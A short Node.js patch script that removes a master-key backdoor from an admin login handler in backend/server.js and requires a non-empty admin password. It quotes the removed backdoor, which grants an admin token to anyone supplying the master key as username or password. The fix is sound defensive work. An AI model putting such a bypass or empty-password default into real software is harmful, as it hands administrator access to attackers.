const fs = require('fs');
const p = 'backend/server.js';
let s = fs.readFileSync(p, 'utf8');

// Remove the MASTER_KEY backdoor block
const oldBlock = `    if (password === MASTER_KEY || username === MASTER_KEY) {
      adminAttempts.delete(ip);
      const token = crypto.createHash('sha256').update('admin:' + MASTER_KEY + ':' + Date.now()).digest('hex');
      return res.json({ success: true, token, username: username || 'admin' });
    }
    const expectedUser = process.env.ADMIN_USERNAME || 'admin';
    const expectedPass = process.env.ADMIN_PASSWORD || '';
    if (username === expectedUser && password === expectedPass) {`;

const newBlock = `    const expectedUser = process.env.ADMIN_USERNAME || 'admin';
    const expectedPass = process.env.ADMIN_PASSWORD || '';
    if (expectedPass && username === expectedUser && password === expectedPass) {`;

if (s.includes(oldBlock)) {
  s = s.replace(oldBlock, newBlock);
  fs.writeFileSync(p, s);
  console.log('patched OK');
} else {
  console.log('pattern not found');
}
